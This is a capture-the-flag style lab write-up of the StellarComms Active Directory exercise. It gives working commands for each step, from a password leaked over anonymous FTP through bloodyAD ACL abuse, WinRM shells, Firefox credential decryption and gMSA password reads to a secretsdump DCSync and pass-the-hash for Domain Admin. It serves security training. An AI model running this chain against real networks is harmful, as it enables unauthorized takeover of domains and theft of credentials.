---
title: "StellarComms"
description: "Anonymous FTP leaks a default password → BloodHound ACL ladder (WriteOwner → ForceChangePassword) → Firefox creds → WriteDacl → ReadGMSAPassword → DCSync to Domain Admin."
date: 2026-12-23
platform: "Windows"
category_label: "Active Directory"
difficulty: "Medium"
lab: "HackSmarter"
tags: [active-directory, bloodhound, acl-abuse, gmsa, dcsync, ftp, firefox-creds]
---

## Executive Summary

- Given a valid username (`junior.analyst`) with an unknown password. Anonymous FTP exposes an onboarding PDF (`Stellar_UserGuide.pdf`) that leaks the **default password**, authenticating `junior.analyst`.
- BloodHound shows `junior.analyst` has **`WriteOwner`** on the `stellarops_control` group. Abuse it with bloodyAD: **take ownership → grant `GenericAll` → add self to the group**.
- The group holds **`ForceChangePassword`** over `ops.controller` → reset the password. `ops.controller` is in **Remote Management Users** → WinRM shell.
- `ops.controller`'s desktop has Firefox. Exfil `key4.db` + `logins.json`, decrypt with firepwd → **`astro.researcher`** credentials.
- `astro.researcher` has **`WriteDacl`** on `eng.payload` → grant `GenericAll` → reset. `eng.payload` has **`ReadGMSAPassword`** over `satlink-service$` → read the gMSA hash.
- `satlink-service$` holds **`GetChangesAll`** on the domain → **DCSync** → `administrator` NT hash → pass-the-hash → **Domain Admin**.

## Setup

A single in-scope host, the Domain Controller `DC-STELLAR` (`10.1.130.118`) in the `stellarcomms.local` domain, reached over VPN. The scenario simulates a compromised remote worker pivoting through the internal AD.

![StellarComms lab scope]({{ '/assets/img/stellarcomms/01-setup.png' | relative_url }})
*The engagement brief: simulate a compromised VPN user and escalate to high-value targets.*

### Objective

Stellar Communications, a regional telecommunications provider, retained the red team for a covert internal network penetration test focused on the resilience of their Active Directory against insider threats and compromised VPN endpoints. The objective is to pivot from a low-privileged foothold to full domain compromise.

### Initial Access

The client provided VPN access and a single username whose password is **not** known up front:

```
Username: junior.analyst
Password: Unknown
```

Recovering that password is the first puzzle, and the DC's exposed services make it straightforward.

## Enumeration

A full `nmap` of `DC-STELLAR` shows a textbook Domain Controller, plus two things that stand out: **anonymous FTP (21)** and **IIS (80)**.

<details markdown="1">
<summary>10.1.130.118 (DC-STELLAR)</summary>

```
# Nmap 7.99 scan initiated as: nmap -p- -sCV -A -oN nmap.txt 10.1.130.118
Nmap scan report for 10.1.130.118

PORT      STATE SERVICE       VERSION
21/tcp    open  ftp           Microsoft ftpd
|_ftp-anon: Anonymous FTP login allowed (FTP code 230)
| ftp-syst:
|_  SYST: Windows_NT
53/tcp    open  domain        Simple DNS Plus
80/tcp    open  http          Microsoft IIS httpd 10.0
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: stellarcomms.local)
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  tcpwrapped
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: stellarcomms.local)
3269/tcp  open  tcpwrapped
3389/tcp  open  ms-wbt-server Microsoft Terminal Services
| rdp-ntlm-info:
|   NetBIOS_Computer_Name: DC-STELLAR
|   DNS_Domain_Name: stellarcomms.local
|_  DNS_Computer_Name: DC-STELLAR.stellarcomms.local
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0
9389/tcp  open  mc-nmf        .NET Message Framing
Service Info: Host: DC-STELLAR; OS: Windows Server 2019 Build 17763
```
</details>

Generate a hosts file so the DC resolves by name, and append it to `/etc/hosts`:

```bash
nxc smb 10.1.130.118 --generate-hosts-file host-stellarComms
cat host-stellarComms
```

![Generate hosts file]({{ '/assets/img/stellarcomms/02-hosts-generate.png' | relative_url }})
*NetExec confirms `DC-STELLAR` in `stellarcomms.local` and writes the host entry.*

![hosts file contents]({{ '/assets/img/stellarcomms/03-hosts-cat.png' | relative_url }})
*`10.1.130.118` mapped to `DC-STELLAR.stellarcomms.local`.*

### Anonymous FTP

The FTP service allows anonymous login. Three directories are present: `Docs`, `IT`, and `Pics`.

```bash
ftp 10.1.130.118
# Name: anonymous  (blank password)
```

![Anonymous FTP login]({{ '/assets/img/stellarcomms/04-ftp-anon.png' | relative_url }})
*Anonymous access is allowed, exposing `Docs`, `IT` and `Pics`.*

Listing the directories, `Docs` holds a set of PDFs and text files, and `IT` holds a `Firefox Setup 91.0esr.exe` installer. Keep that Firefox detail in mind: it pays off later.

![FTP directory listing]({{ '/assets/img/stellarcomms/05-ftp-listing.png' | relative_url }})
*`Docs` carries several PDFs (including `Stellar_UserGuide.pdf`); `IT` ships a Firefox ESR installer.*

### The default password

`Stellar_UserGuide.pdf` is an onboarding notice. It tells new users their account is provisioned with a **default password** for testing, and to change it after first login, a change this account clearly never made.

![Default password in the onboarding PDF]({{ '/assets/img/stellarcomms/06-pdf-password.png' | relative_url }})
*The onboarding PDF leaks the provisioned default password (value redacted).*

That password validates `junior.analyst` over SMB. Enumerating shares gives the usual read access to `IPC$`, `NETLOGON` and `SYSVOL`:

```bash
nxc smb 10.1.130.118 -u 'junior.analyst' -p '<redacted>'
nxc smb 10.1.130.118 -u 'junior.analyst' -p '<redacted>' --shares
```

![SMB auth and shares as junior.analyst]({{ '/assets/img/stellarcomms/07-smb-shares.png' | relative_url }})
*`junior.analyst` authenticates; standard read access on the default shares.*

With valid domain credentials, collect the graph with `bloodhound-python`:

```bash
bloodhound-python -c all -u junior.analyst -p '<redacted>' --domain stellarcomms.local -ns 10.1.130.118 --zip
```

![BloodHound collection]({{ '/assets/img/stellarcomms/08-bloodhound.png' | relative_url }})
*Collecting all methods against the DC and zipping the output for import.*

## Access as `ops.controller`

BloodHound shows `junior.analyst` holds **`WriteOwner`** over the `stellarops_control` group.

![WriteOwner over stellarops_control]({{ '/assets/img/stellarcomms/09-writeowner-graph.png' | relative_url }})
*`junior.analyst` → `WriteOwner` → `stellarops_control`.*

<div class="callout" markdown="1">

### Turning `WriteOwner` into group membership

`WriteOwner` lets you set yourself as the **owner** of an object, but ownership alone is not write access to its members. The abuse is a three-step chain:

1. **Set owner.** Make `junior.analyst` the owner of the group. The owner can always rewrite the object's DACL.
2. **Grant `GenericAll`.** As owner, add a full-control ACE for yourself on the group.
3. **Add member.** With `GenericAll` (which includes `WriteMember`), add `junior.analyst` to the group, inheriting every right the group holds.

bloodyAD performs each step with a single verb (`set owner`, `add genericAll`, `add groupMember`), no manual ACL editing required.

</div>

Walk the three steps:

```bash
bloodyad -d stellarcomms.local -u junior.analyst -p '<redacted>' --host 10.1.130.118 set owner 'CN=STELLAROPS-CONTROL,CN=Users,DC=stellarcomms,DC=local' 'junior.analyst'
```

![Set owner of the group]({{ '/assets/img/stellarcomms/10-set-owner.png' | relative_url }})
*`junior.analyst` is now the owner of `STELLAROPS-CONTROL`.*

```bash
bloodyad -d stellarcomms.local -u junior.analyst -p '<redacted>' --host 10.1.130.118 add genericAll 'CN=STELLAROPS-CONTROL,CN=Users,DC=stellarcomms,DC=local' 'junior.analyst'
```

![Grant GenericAll on the group]({{ '/assets/img/stellarcomms/11-genericall.png' | relative_url }})
*As owner, grant ourselves `GenericAll` over the group.*

```bash
bloodyad -d stellarcomms.local -u junior.analyst -p '<redacted>' --host 10.1.130.118 add groupMember 'STELLAROPS-CONTROL' 'junior.analyst'
```

![Add self to the group]({{ '/assets/img/stellarcomms/12-add-member.png' | relative_url }})
*`junior.analyst` is added to `STELLAROPS-CONTROL`, inheriting its rights.*

The payoff: `stellarops_control` has **`ForceChangePassword`** over `ops.controller`, and we are now a member.

![ForceChangePassword over ops.controller]({{ '/assets/img/stellarcomms/13-forcechange-graph.png' | relative_url }})
*The group → `ForceChangePassword` → `ops.controller`.*

Reset `ops.controller`'s password without knowing the old one:

```bash
bloodyad -d stellarcomms.local -u junior.analyst -p '<redacted>' --host 10.1.130.118 set password ops.controller 'Password123@'
```

![Reset ops.controller password]({{ '/assets/img/stellarcomms/14-reset-ops.png' | relative_url }})
*Password changed successfully.*

`ops.controller` has no outbound object control, but it belongs to **Remote Management Users**, which means WinRM access.

![ops.controller in Remote Management Users]({{ '/assets/img/stellarcomms/15-remote-mgmt.png' | relative_url }})
*`ops.controller` is a member of `Remote Management Users`.*

```bash
evil-winrm -i 10.1.130.118 -u ops.controller -p 'Password123@'
```

![WinRM shell as ops.controller]({{ '/assets/img/stellarcomms/16-evil-winrm-ops.png' | relative_url }})
*Interactive WinRM shell as `ops.controller`.*

## Access as `astro.researcher`

A `tree` of the user profiles shows a Firefox installer on `ops.controller`'s desktop, the installer we first saw over FTP. Where Firefox is installed, saved browser credentials are worth hunting.

![User profile tree]({{ '/assets/img/stellarcomms/17-tree.png' | relative_url }})
*`ops.controller`'s desktop carries the Firefox ESR installer alongside `user.txt`.*

Firefox stores saved logins encrypted in a profile directory; decrypting them needs two files: **`key4.db`** (the key material) and **`logins.json`** (the encrypted credentials). (Technique reference: [Harvesting Browser Credentials](https://apr4h.github.io/2019-12-20-Harvesting-Browser-Credentials/).) List the profiles:

![Firefox profiles]({{ '/assets/img/stellarcomms/18-ff-profiles.png' | relative_url }})
*Two profiles; `v8mn7ijj.default-esr` holds the credential artifacts.*

Download both files back to Kali over the WinRM session:

```powershell
download key4.db
download logins.json
```

![Download key4.db and logins.json]({{ '/assets/img/stellarcomms/19-download-creds.png' | relative_url }})
*Pulling the Firefox key material and encrypted logins to the attack box.*

Decrypt the profile with firepwd:

```bash
python firepwd-ng.py -d /home/kali/hackSmarter/StellarComms/firefox-creds
```

![firepwd decrypts the stored login]({{ '/assets/img/stellarcomms/20-firepwd.png' | relative_url }})
*firepwd recovers `astro.researcher`'s credentials from the Firefox profile (value redacted).*

The recovered password validates `astro.researcher` on SMB:

```bash
nxc smb 10.1.130.118 -u 'astro.researcher' -p '<redacted>'
```

![astro.researcher validates on SMB]({{ '/assets/img/stellarcomms/21-astro-smb.png' | relative_url }})
*`astro.researcher` authenticates to the domain.*

## Access as `eng.payload`

As `astro.researcher`, BloodHound shows **`WriteDacl`** over `eng.payload`. `WriteDacl` lets us rewrite the target's DACL, so we grant ourselves `GenericAll`.

![WriteDacl over eng.payload]({{ '/assets/img/stellarcomms/22-writedacl-graph.png' | relative_url }})
*`astro.researcher` → `WriteDacl` → `eng.payload`.*

```bash
bloodyad -d stellarcomms.local -u astro.researcher -p '<redacted>' --host 10.1.130.118 add genericAll 'eng.payload' 'astro.researcher'
```

![Grant GenericAll on eng.payload]({{ '/assets/img/stellarcomms/23-genericall-eng.png' | relative_url }})
*`astro.researcher` now has `GenericAll` on `eng.payload`.*

With `GenericAll`, reset `eng.payload`'s password:

```bash
bloodyad -d stellarcomms.local -u astro.researcher -p '<redacted>' --host 10.1.130.118 set password 'eng.payload' 'Password123@'
```

![Reset eng.payload password]({{ '/assets/img/stellarcomms/24-reset-eng.png' | relative_url }})
*Password changed successfully.*

## Owning `satlink-service$` (gMSA)

`eng.payload` has **`ReadGMSAPassword`** over the `satlink-service$` group Managed Service Account.

![ReadGMSAPassword over satlink-service$]({{ '/assets/img/stellarcomms/25-readgmsa-graph.png' | relative_url }})
*`eng.payload` → `ReadGMSAPassword` → `satlink-service$`.*

<div class="callout" markdown="1">

### gMSA passwords

A **group Managed Service Account** has its password generated and rotated automatically by AD. The plaintext blob (`msDS-ManagedPassword`) is retrievable over LDAP, but only by principals listed in the account's `PrincipalsAllowedToReadPassword`. Here that list includes `eng.payload`, so we can read the managed password and derive its NT hash directly, no cracking involved.

</div>

Read the gMSA password with NetExec and recover its NT hash:

```bash
nxc ldap 10.1.130.118 -u 'eng.payload' -p 'Password123@' --gmsa
```

![Read the gMSA password]({{ '/assets/img/stellarcomms/26-gmsa-read.png' | relative_url }})
*NetExec reads `satlink-service$`'s managed password and prints its NT hash (redacted).*

## Domain Admin: DCSync

The last hop: `satlink-service$` holds **`GetChangesAll`** on the domain object. Combined with `GetChanges`, that is the pair of rights behind **DCSync**, letting the account replicate secrets straight out of NTDS.

![GetChangesAll over the domain]({{ '/assets/img/stellarcomms/27-getchangesall-graph.png' | relative_url }})
*`satlink-service$` → `GetChangesAll` → `stellarcomms.local`.*

DCSync the domain using the gMSA hash:

```bash
impacket-secretsdump -hashes :<satlink-service$-hash> 'stellarcomms.local/satlink-service$@10.1.130.118' -just-dc
```

![DCSync dump via satlink-service$]({{ '/assets/img/stellarcomms/28-secretsdump.png' | relative_url }})
*NTDS secrets replicated via `satlink-service$`, including the `administrator` hash (hashes redacted).*

Pass the `administrator` NT hash to WinRM for an interactive shell and the root flag:

```bash
evil-winrm -i DC-STELLAR.stellarcomms.local -u administrator -H <administrator-hash>
```

![Pass-the-hash as administrator]({{ '/assets/img/stellarcomms/29-pth-admin.png' | relative_url }})
*Pass-the-hash login as `stellarcomms\administrator`: **Domain Admin**, root flag captured (redacted).*

## Takeaways

- **Anonymous FTP is a credential leak waiting to happen.** A single readable onboarding PDF handed over the entire foothold; always enumerate anonymous shares and read every document.
- **`WriteOwner` is a full path, not a dead end.** Ownership → DACL write → `GenericAll` → group membership turns a single misconfigured ACE into inherited group rights (here, `ForceChangePassword`).
- **Browser credential stores are loot.** `key4.db` + `logins.json` + firepwd pivoted one shell into an entirely different user with new graph edges.
- **gMSA read rights are as good as the hash.** `ReadGMSAPassword` hands you a usable NT hash with no cracking; treat `PrincipalsAllowedToReadPassword` as a privileged group.
- **Chain the ACLs to the domain object.** The finale wasn't an exploit but a sequence of delegated rights (`WriteOwner` → `WriteDacl` → `ReadGMSAPassword` → `GetChangesAll`) ending in DCSync. BloodHound maps the whole ladder if you follow the outbound control.
